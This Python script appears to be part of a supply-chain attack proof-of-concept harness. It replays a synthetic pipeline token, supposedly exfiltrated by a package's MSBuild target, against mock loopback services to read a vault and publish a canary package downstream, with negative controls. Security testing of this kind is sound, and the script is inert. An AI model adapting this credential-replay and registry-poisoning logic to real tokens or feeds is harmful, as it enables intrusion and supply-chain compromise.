#!/usr/bin/env python3
"""H42W25 attacker-side replay stand-in (inert). Multi-hop.

Reads the exfiltration receipt the loopback collector received from the package MSBuild target during F#
dependency resolution (a synthetic pipeline token + a synthetic developer credential; both inert canaries), then
- exactly as an attacker operating from their own infrastructure would - spends the stolen synthetic token
against two mock protected services on loopback:

  1. POST /vault-read       -> privileged internal data, only released for a valid synthetic bearer token
  2. POST /registry-publish -> publishes a staged inert canary package into the next-hop downstream folder feed
                               (supply-chain write privilege); a downstream consumer then resolves it.

Negative controls are measured in the same replay: no token -> 401, wrong token -> 401.
Loopback only; inert canaries; no external publication; no real credential.
"""
import argparse
import json
import os
import pathlib
import urllib.error
import urllib.request

EVID = pathlib.Path(os.environ["H42W25_COLLECTOR_EVIDENCE"])
PORT = int(os.environ.get("H42W25_COLLECTOR_PORT", "27843"))
BASE = "http://127.0.0.1:%d" % PORT


def call(path, data=b"", token=None):
    req = urllib.request.Request(BASE + path, data=data, method="POST")
    if token is not None:
        req.add_header("Authorization", "Bearer %s" % token)
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--exfil-arm", required=True)
    ap.add_argument("--token-env", required=True)
    ap.add_argument("--canary", required=True)
    ap.add_argument("--out", required=True)
    a = ap.parse_args()

    expected = os.environ.get(a.token_env, "")
    exfil = EVID / ("EXFIL-RECEIVED-arm-%s.txt" % a.exfil_arm)
    res = {"exfil_arm": a.exfil_arm, "expected_token_slot_env": a.token_env}
    if not exfil.is_file():
        res["result"] = "NO-EXFIL"
        (EVID / a.out).write_text(json.dumps(res, indent=2) + "\n")
        print("REPLAY-FAIL: no exfil receipt for arm %s" % a.exfil_arm)
        return 2
    lines = exfil.read_text(encoding="utf-8", errors="replace").splitlines()
    stolen = lines[1].strip() if len(lines) > 1 else ""
    devcred = lines[2].strip() if len(lines) > 2 else ""
    res["stolen_token_matches_pipeline_slot"] = bool(expected) and stolen == expected
    res["stolen_token_sha256"] = __import__("hashlib").sha256(stolen.encode()).hexdigest() if stolen else ""
    res["stolen_developer_credential_present"] = bool(devcred)
    res["stolen_token_note"] = "inert synthetic canary marked NOT-A-SECRET"

    # negative controls (measured in the same run, same mock service)
    st_no, _ = call("/vault-read")
    res["negative_control_no_token_vault_status"] = st_no
    st_wrong, _ = call("/vault-read", token="H42W25-DELIBERATELY-WRONG-TOKEN")
    res["negative_control_wrong_token_vault_status"] = st_wrong

    if not stolen or stolen != expected:
        res["result"] = "REPLAY-FAIL-TOKEN-MISMATCH"
        (EVID / a.out).write_text(json.dumps(res, indent=2) + "\n")
        print("REPLAY-FAIL: exfiltrated value is not the expected synthetic pipeline slot")
        return 3

    status, body = call("/vault-read", token=stolen)
    res["vault_read_status"] = status
    res["vault_read_body"] = body
    print("REPLAY vault-read status=%s" % status)

    status2, body2 = call("/registry-publish", data=a.canary.encode(), token=stolen)
    res["registry_publish_status"] = status2
    res["registry_publish_body"] = body2
    print("REPLAY registry-publish status=%s" % status2)

    res["result"] = "REPLAY-OK" if status == 200 and status2 == 201 else "REPLAY-PARTIAL"
    (EVID / a.out).write_text(json.dumps(res, indent=2) + "\n")
    print(res["result"])
    return 0 if res["result"] == "REPLAY-OK" else 4


if __name__ == "__main__":
    raise SystemExit(main())
